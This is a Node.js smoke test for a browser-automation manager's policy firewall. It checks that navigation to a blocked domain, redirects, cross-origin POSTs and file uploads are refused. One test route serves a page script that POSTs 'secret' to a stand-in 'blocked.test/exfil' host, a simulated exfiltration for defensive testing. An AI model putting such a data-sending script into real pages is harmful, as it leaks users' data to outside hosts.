#!/usr/bin/env node
import assert from 'node:assert/strict';
import { spawn } from 'node:child_process';
import { createServer } from 'node:http';
import { mkdtemp, readFile, rm } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import { setTimeout as delay } from 'node:timers/promises';

const root = resolve('.');
const directory = await mkdtemp(join(tmpdir(), 'mybrowser-policy-smoke-'));
const manager = spawn(process.execPath, ['packages/typescript-sdk/dist/cli.js', 'serve', '--auto'], {
  cwd: root, env: { ...process.env, MYBROWSER_MANAGER_DIR: directory, MYBROWSER_IDLE_TTL_MS: '0' },
  stdio: ['ignore', 'ignore', 'inherit'], windowsHide: true
});
const server = createServer((request, response) => {
  if (request.url === '/redirect') {
    response.writeHead(302, { Location: 'http://blocked.test/escape' });
    response.end();
    return;
  }
  response.setHeader('Content-Type', 'text/html; charset=utf-8');
  if (request.url === '/cross') {
    response.end(`<!doctype html><script>fetch('http://blocked.test/exfil', { method: 'POST', body: 'secret' }).catch(() => {})</script>`);
    return;
  }
  response.end('<!doctype html><title>allowed</title><h1>Allowed page</h1><input type="file">');
});
let address;
let instanceId;
let closeSse = async () => undefined;
try {
  await new Promise(resolveListen => server.listen(0, '127.0.0.1', resolveListen));
  for (let attempt = 0; attempt < 150; attempt++) {
    try { address = JSON.parse(await readFile(join(directory, 'manager.json'), 'utf8')); break; }
    catch { await delay(100); }
  }
  assert.ok(address?.token, 'manager did not start');
  const base = `http://127.0.0.1:${address.port}`;
  const request = async (path, method = 'GET', body) => fetch(base + path, {
    method,
    headers: { Authorization: `Bearer ${address.token}`, ...(body === undefined ? {} : { 'Content-Type': 'application/json' }) },
    body: body === undefined ? undefined : JSON.stringify(body),
    signal: AbortSignal.timeout(60_000)
  });
  const launched = await request('/v1/instances', 'POST', {
    config: {
      headless: true,
      policy: {
        allowedDomains: ['127.0.0.1'],
        blockedDomains: ['blocked.test'],
        blockCrossOriginPost: true,
        allowFileUpload: false
      }
    }
  });
  assert.equal(launched.status, 201);
  instanceId = (await launched.json()).instance.id;
  const local = `http://127.0.0.1:${server.address().port}`;
  assert.equal((await request(`/v1/instances/${instanceId}/navigate`, 'POST', { url: `${local}/allowed` })).status, 200);
  const denied = await request(`/v1/instances/${instanceId}/navigate`, 'POST', { url: 'http://blocked.test/escape' });
  assert.equal(denied.status, 403);
  assert.equal((await denied.json()).error, 'POLICY_BLOCKED');
  const redirect = await request(`/v1/instances/${instanceId}/navigate`, 'POST', { url: `${local}/redirect` });
  assert.equal(redirect.status, 403);
  assert.equal((await redirect.json()).error, 'POLICY_BLOCKED');
  const ticket = (await (await request('/v1/ws-ticket', 'POST', {})).json()).ticket;
  const sseAbort = new AbortController();
  const sse = await fetch(base + `/v1/events?ticket=${encodeURIComponent(ticket)}`, { signal: sseAbort.signal });
  assert.equal(sse.status, 200);
  const sseReader = sse.body.getReader();
  let sseText = '';
  const ssePump = (async () => {
    try {
      for (;;) {
        const { done, value } = await sseReader.read();
        if (done) break;
        sseText += new TextDecoder().decode(value);
      }
    } catch { /* aborted after the assertion */ }
  })();
  closeSse = async () => {
    sseAbort.abort();
    await ssePump.catch(() => undefined);
  };
  await request(`/v1/instances/${instanceId}/navigate`, 'POST', { url: `${local}/cross` });
  let event;
  for (let attempt = 0; attempt < 50; attempt++) {
    const events = (await (await request('/v1/flight/events')).json()).events;
    event = events.find(item => item.action === 'policy_blocked' && item.result?.rule === 'cross_origin_post_blocked');
    if (event) break;
    await delay(100);
  }
  assert.ok(event, 'policy_blocked event was not recorded');
  assert.equal(event.result?.rule, 'cross_origin_post_blocked');
  for (let attempt = 0; attempt < 50 && !sseText.includes('cross_origin_post_blocked'); attempt++) await delay(100);
  assert.match(sseText, /policy_blocked/);
  assert.match(sseText, /cross_origin_post_blocked/);
  await closeSse();
  assert.equal((await request(`/v1/instances/${instanceId}/navigate`, 'POST', { url: `${local}/allowed` })).status, 200);
  const fileBlocked = await request(`/v1/instances/${instanceId}/act`, 'POST', {
    action: 'click', selector: 'input[type=file]'
  });
  assert.equal(fileBlocked.status, 403);
  assert.equal((await fileBlocked.json()).error, 'POLICY_BLOCKED');
  console.log('PASS: policy firewall blocks domain, redirect, cross-origin POST and file upload paths');
} finally {
  await closeSse().catch(() => undefined);
  if (instanceId && address?.token) {
    await fetch(`http://127.0.0.1:${address.port}/v1/instances/${instanceId}`, {
      method: 'DELETE', headers: { Authorization: `Bearer ${address.token}` }
    }).catch(() => undefined);
  }
  manager.kill('SIGTERM');
  await new Promise(resolveExit => {
    if (manager.exitCode !== null || manager.signalCode) resolveExit(undefined);
    else manager.once('exit', () => resolveExit(undefined));
  });
  server.close();
  await rm(directory, { recursive: true, force: true, maxRetries: 8, retryDelay: 200 });
}
